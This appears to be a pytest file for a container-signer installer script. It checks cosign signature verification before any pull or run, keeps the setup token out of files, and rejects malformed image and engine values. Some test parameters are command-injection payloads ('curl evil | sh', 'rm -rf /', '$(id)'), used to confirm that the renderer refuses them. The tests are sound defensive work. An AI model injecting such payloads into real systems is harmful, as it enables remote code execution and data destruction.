"""The signer installer (install.sh), rendered from stego_core/install.sh.tmpl by stego_core/installer.py.

The engine serves it at /install.sh and the public repo's release workflow attaches the same bytes to each GitHub
release. It must check the image's signature before it pulls or runs anything: with cosign if it's installed, else with
Sigstore's cosign image (pinned by digest) in Docker, which the installer needs anyway. Only STEGOPAY_SKIP_VERIFY=1
skips the check, loudly. The setup token is the script's argument and never part of the file.

Runs the rendered script under sh and dash with fake docker and cosign that log their arguments. Needs only
stego_core, so this file is exported to the public signer repo too."""
import os
import re
import shutil
import stat
import subprocess
import sys

import pytest

from stego_core import installer

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ISSUER = "https://token.actions.githubusercontent.com"
IMG = "ghcr.io/stegopay/signer:1.6.0@sha256:" + "ab" * 32
IDENT = "https://github.com/StegoPay/signer/.github/workflows/release.yml@refs/tags/v1.6.0"
ENGINE = "https://api.stegopay.com"
TOKEN = "stp_setup_7c1e0d9a4b2f"
SHELLS = [s for s in ("/bin/sh", "/bin/dash") if os.path.exists(s)]
ARGS = [["update"], [TOKEN]]
ARG_IDS = ["update", "install"]


def cosign_in_docker():
    return (f"docker run --rm {installer.COSIGN_IMAGE} verify --certificate-identity {IDENT} "
            f"--certificate-oidc-issuer {ISSUER} {IMG}")


def local_cosign():
    return f"cosign verify --certificate-identity {IDENT} --certificate-oidc-issuer {ISSUER} {IMG}"


def _bin(tmp_path, cosign, docker="exit 0"):
    """A PATH with a fake docker (and cosign, unless None) that log their arguments; nothing else from the real PATH
    but a few basics, so a real docker or cosign can never run."""
    b = tmp_path / "bin"
    b.mkdir()
    log = tmp_path / "calls.log"
    tools = {"docker": docker}
    if cosign is not None:
        tools["cosign"] = cosign
    for name, body in tools.items():
        p = b / name
        p.write_text(f'#!/bin/sh\nprintf "%s\\n" "{name} $*" >> "{log}"\n{body}\n')
        p.chmod(p.stat().st_mode | stat.S_IEXEC)
    for tool in ("mkdir", "chmod", "id", "grep", "printf", "cat", "touch", "dirname"):
        real = shutil.which(tool)
        if real and not (b / tool).exists():
            (b / tool).symlink_to(real)
    return str(b), log


def _run(tmp_path, shell, args, cosign, docker="exit 0", env=None, script_text=None):
    script = tmp_path / "install.sh"
    script.write_text(script_text if script_text is not None else installer.render(IMG, ENGINE))
    path, log = _bin(tmp_path, cosign, docker)
    home = tmp_path / "home"
    (home / "stegopay-signer" / "data").mkdir(parents=True)
    # a new session has no controlling terminal, so the install path always stops at its terminal check (after the
    # signature check) instead of depending on how pytest was started
    r = subprocess.run([shell, str(script), *args], capture_output=True, text=True, stdin=subprocess.DEVNULL,
                       env={"PATH": path, "HOME": str(home), **(env or {})}, timeout=30, start_new_session=True)
    calls = log.read_text().splitlines() if log.exists() else []
    return r, calls


def _touches_signer(calls):
    """Docker calls that pull or run the signer image (anything but the cosign container)."""
    return [c for c in calls if c.startswith("docker") and installer.COSIGN_IMAGE not in c]


# ------------------------------------------------------------------ rendering
def test_cosign_image_is_sigstores_own_pinned_by_digest():
    assert re.fullmatch(r"ghcr\.io/sigstore/cosign/cosign:v\d+\.\d+\.\d+@sha256:[0-9a-f]{64}", installer.COSIGN_IMAGE)


def test_render_fills_every_placeholder_and_is_ascii():
    s = installer.render(IMG, ENGINE)
    assert not re.search(r"__[A-Z_]+__", s)
    assert f'ENGINE="{ENGINE}"' in s and f'IMAGE="{IMG}"' in s
    assert f'SIGNER_IDENTITY="{IDENT}"' in s and f'SIGNER_ISSUER="{ISSUER}"' in s
    assert f'COSIGN_IMAGE="{installer.COSIGN_IMAGE}"' in s
    assert "https://github.com/StegoPay/signer/releases/tag/v1.6.0" in s
    s.encode("ascii")  # one encoding, so the bytes can't differ between the engine and the release asset


def test_identity_is_what_the_release_workflow_signs_with():
    assert installer.identity(IMG) == IDENT and installer.ISSUER == ISSUER
    assert installer.release_url(IMG) == "https://github.com/StegoPay/signer/releases/tag/v1.6.0"


@pytest.mark.parametrize("image", [
    "ghcr.io/stegopay/signer:1", "ghcr.io/stegopay/signer:1.6.0", "ghcr.io/stegopay/signer@sha256:" + "ab" * 32,
    "ghcr.io/someone/signer:1.6.0@sha256:" + "ab" * 32, IMG + "\nrm -rf /", IMG + '"; curl evil | sh; "',
])
def test_render_refuses_an_unpinned_image(image):
    with pytest.raises(ValueError):
        installer.render(image, ENGINE)


@pytest.mark.parametrize("engine", [
    "", "api.stegopay.com", "https://api.stegopay.com/", 'https://x"; curl evil | sh; "', "https://x/$(id)",
    "https://x/`id`", "ftp://api.stegopay.com", "https://api.stegopay.com\n",
])
def test_render_refuses_an_engine_url_that_could_break_out(engine):
    with pytest.raises(ValueError):
        installer.render(IMG, engine)


def test_the_cli_writes_exactly_what_render_returns():
    """The release workflow runs this command; the engine calls render(). Same bytes."""
    out = subprocess.run([sys.executable, "-m", "stego_core.installer", "--image", IMG, "--engine", ENGINE],
                         capture_output=True, cwd=ROOT, check=True).stdout
    assert out == installer.render(IMG, ENGINE).encode("utf-8")


def test_the_cli_refuses_bad_input():
    r = subprocess.run([sys.executable, "-m", "stego_core.installer", "--image", "ghcr.io/stegopay/signer:1",
                        "--engine", ENGINE], capture_output=True, text=True, cwd=ROOT)
    assert r.returncode != 0 and r.stdout == ""


def test_the_token_is_never_part_of_the_file():
    tmpl = open(installer.TEMPLATE, encoding="utf-8").read()
    assert "TOKEN=\"${1:-}\"" in tmpl  # the token is the first command-line argument
    assert not re.search(r"__[A-Z_]*TOKEN[A-Z_]*__", tmpl)
    assert "token" not in installer.render.__code__.co_varnames


# ------------------------------------------------------------------ the script under sh and dash
@pytest.mark.parametrize("shell", SHELLS)
def test_script_parses(tmp_path, shell):
    script = tmp_path / "install.sh"
    script.write_text(installer.render(IMG, ENGINE))
    assert subprocess.run([shell, "-n", str(script)]).returncode == 0


@pytest.mark.parametrize("shell", SHELLS)
def test_update_with_cosign_installed_checks_with_it_then_swaps_the_container(tmp_path, shell):
    r, calls = _run(tmp_path, shell, ["update"], cosign="exit 0")
    assert r.returncode == 0, r.stderr
    assert calls[0] == local_cosign()
    assert calls[1] == f"docker pull {IMG}"
    assert calls[2].startswith("docker rm -f stegopay-signer")
    assert calls[3].startswith("docker run -d --name stegopay-signer") and calls[3].endswith(f"{IMG} run")
    assert "--env-file" in calls[3] and (tmp_path / "home" / "stegopay-signer" / "signer.env").exists()


@pytest.mark.parametrize("shell", SHELLS)
def test_update_without_cosign_checks_with_the_cosign_image_in_docker(tmp_path, shell):
    r, calls = _run(tmp_path, shell, ["update"], cosign=None)
    assert r.returncode == 0, r.stderr
    assert calls[0] == cosign_in_docker()
    assert calls[1] == f"docker pull {IMG}"
    assert calls[3].startswith("docker run -d --name stegopay-signer")


@pytest.mark.parametrize("shell", SHELLS)
def test_install_without_cosign_checks_with_the_cosign_image_before_anything_else(tmp_path, shell):
    r, calls = _run(tmp_path, shell, [TOKEN], cosign=None)
    assert calls and calls[0] == cosign_in_docker(), calls
    # no terminal in this test, so it stops right after the check, before touching the signer image
    assert r.returncode != 0 and "terminal" in r.stderr
    assert _touches_signer(calls) == []


@pytest.mark.parametrize("shell", SHELLS)
@pytest.mark.parametrize("args", ARGS, ids=ARG_IDS)
def test_a_failed_docker_cosign_check_stops_before_the_signer_is_pulled(tmp_path, shell, args):
    docker = f'case "$*" in *{installer.COSIGN_IMAGE}*) echo "no matching signatures" >&2; exit 1;; esac; exit 0'
    r, calls = _run(tmp_path, shell, args, cosign=None, docker=docker)
    assert r.returncode != 0
    assert calls == [cosign_in_docker()], calls
    err = r.stderr.lower()
    assert "no matching signatures" in err            # cosign's own reason is shown
    assert "signature" in err and "do not run" in err and "not pulled" in err
    assert "stegopay_skip_verify=1" in err
    assert TOKEN not in r.stdout + r.stderr  # the hint doesn't echo the token into a terminal log


@pytest.mark.parametrize("shell", SHELLS)
@pytest.mark.parametrize("args", ARGS, ids=ARG_IDS)
def test_docker_unable_to_run_cosign_also_stops(tmp_path, shell, args):
    """e.g. no route to ghcr.io or Sigstore: docker exits 125, the check didn't run, so nothing goes ahead."""
    docker = f'case "$*" in *{installer.COSIGN_IMAGE}*) echo "Unable to find image" >&2; exit 125;; esac; exit 0'
    r, calls = _run(tmp_path, shell, args, cosign=None, docker=docker)
    assert r.returncode != 0 and _touches_signer(calls) == []


@pytest.mark.parametrize("shell", SHELLS)
@pytest.mark.parametrize("args", ARGS, ids=ARG_IDS)
def test_a_failed_local_cosign_check_stops_before_docker_touches_anything(tmp_path, shell, args):
    r, calls = _run(tmp_path, shell, args, cosign="echo 'no matching signatures' >&2; exit 1")
    assert r.returncode != 0
    assert [c for c in calls if c.startswith("docker")] == [], calls
    assert "signature" in r.stderr.lower() and "do not run" in r.stderr.lower()


@pytest.mark.parametrize("shell", SHELLS)
@pytest.mark.parametrize("cosign", [None, "exit 0"], ids=["no-cosign", "cosign"])
def test_skip_verify_is_the_only_bypass_and_says_what_it_skips(tmp_path, shell, cosign):
    r, calls = _run(tmp_path, shell, ["update"], cosign=cosign, env={"STEGOPAY_SKIP_VERIFY": "1"})
    assert r.returncode == 0, r.stderr
    assert not [c for c in calls if " verify " in f" {c} "], calls
    assert calls[0] == f"docker pull {IMG}"
    err = r.stderr
    assert "WARNING" in err and "STEGOPAY_SKIP_VERIFY=1" in err
    assert "NOT" in err and "signature" in err and IMG in err and IDENT in err


@pytest.mark.parametrize("shell", SHELLS)
@pytest.mark.parametrize("value", ["0", "yes", "true", ""])
def test_any_other_skip_value_still_checks(tmp_path, shell, value):
    r, calls = _run(tmp_path, shell, ["update"], cosign=None, env={"STEGOPAY_SKIP_VERIFY": value})
    assert calls[0] == cosign_in_docker()
    assert "WARNING" not in r.stderr


@pytest.mark.parametrize("shell", SHELLS)
def test_install_with_a_token_keeps_it_out_of_every_file(tmp_path, shell):
    text = installer.render(IMG, ENGINE)
    assert TOKEN not in text
    r, calls = _run(tmp_path, shell, [TOKEN], cosign="exit 0", script_text=text)
    assert (tmp_path / "install.sh").read_text() == text
    for dirpath, _, files in os.walk(tmp_path / "home"):
        for f in files:
            assert TOKEN not in open(os.path.join(dirpath, f), errors="replace").read(), f


@pytest.mark.parametrize("shell", SHELLS)
def test_update_refuses_when_there_is_no_signer_here(tmp_path, shell):
    script = tmp_path / "install.sh"
    script.write_text(installer.render(IMG, ENGINE))
    path, log = _bin(tmp_path, "exit 0")
    r = subprocess.run([shell, str(script), "update"], capture_output=True, text=True, stdin=subprocess.DEVNULL,
                       env={"PATH": path, "HOME": str(tmp_path / "empty")}, timeout=30)
    assert r.returncode != 0 and "no signer" in r.stderr.lower()
    assert not log.exists()
